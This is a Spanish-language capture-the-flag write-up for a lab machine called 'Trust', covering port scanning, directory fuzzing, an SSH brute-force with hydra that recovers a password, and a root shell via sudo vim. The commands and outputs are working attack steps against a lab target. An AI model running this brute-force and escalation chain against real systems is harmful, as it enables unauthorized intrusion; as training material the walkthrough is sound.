# Trust

Dificultad: Muy fácil

## Reconocimiento

```
ping -c 1 172.18.0.2
```

> PING 172.18.0.2 (172.18.0.2) 56(84) bytes of data.\
> 64 bytes from 172.18.0.2: icmp\_seq=1 ttl=64 time=0.053 ms
>
> \--- 172.18.0.2 ping statistics ---\
> 1 packets transmitted, 1 received, 0% packet loss, time 0ms\
> rtt min/avg/max/mdev = 0.053/0.053/0.053/0.000 ms

**TTL=64** → Posible sistema Linux

Host activo y respondiendo

```
nmap -p- -sS --min-rate 5000 --open -vvv -n -Pn 172.18.0.2
```

**Puertos abiertos:**

* **22/tcp** - SSH
* **80/tcp** - HTTP

```
nmap -sCV -p22,80 172.18.0.2
```

**Servicios detectados:**

* **SSH:** OpenSSH 9.2p1 Debian
* **HTTP:** Apache 2.4.57 (Debian)

Al conectarnos al puerto 80, se encuentra la página por defecto de Apache "It works". Por ello intentamos hacer un **fuzzing** de directorios para encontrar algo:&#x20;

```
gobuster dir -u http://172.18.0.2/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,php,txt,php.bak
```

Con esto se encuentra un hallazgo crítico, que muestra el siguiente mensaje:

* `secret.php` → **"Hola Mario, Esta web no se puede hackear."**

## Explotación

Suponiendo que Mario es el usuario de la máquina, vamos a intentar acceder a ella usando el protocolo **SSH**. Como no tenemos la contraseña, se puede intentar hacer un ataque de fuerza bruta con **hydra** y **rockyou.txt**:

```
hydra -l mario -P /usr/share/wordlists/seclists/Passwords/Leaked-Databases/rockyou.txt ssh://172.18.0.2
```

> \[DATA] attacking ssh://172.18.0.2:22/\
> \[22]\[ssh] host: 172.18.0.2 login: mario password: chocolate\
> 1 of 1 target successfully completed, 1 valid password found

¡Se encuentra la contraseña **chocolate**!

> Last login: Wed Mar 20 09:54:46 2024 from 192.168.0.21\
> mario@f029ea60a829:\~$

Estamos dentro.

## Escalada

Como el usuario mario no se puede convertir en root, vamos a intentar ver que archivos pueden tener permisos **SUID**:

```
find / -perm -4000 2>/dev/null
```

> /usr/lib/openssh/ssh-keysign\
> /usr/bin/mount\
> /usr/bin/chsh\
> /usr/bin/su\
> /usr/bin/passwd\
> /usr/bin/newgrp\
> /usr/bin/chfn\
> /usr/bin/gpasswd\
> /usr/bin/umount\
> /usr/bin/sudo

No hay nada relevante. Vamos a probar con **sudo -l**, para ver si se puede ejecutar algun archivo como root.

> User mario may run the following commands on f029ea60a829:\
> (ALL) /usr/bin/vim

Ejecutar vim como root puede traer problemas...

```
sudo vim -c ':!/bin/sh'
```

> whoami
>
> root

¡Hecho!
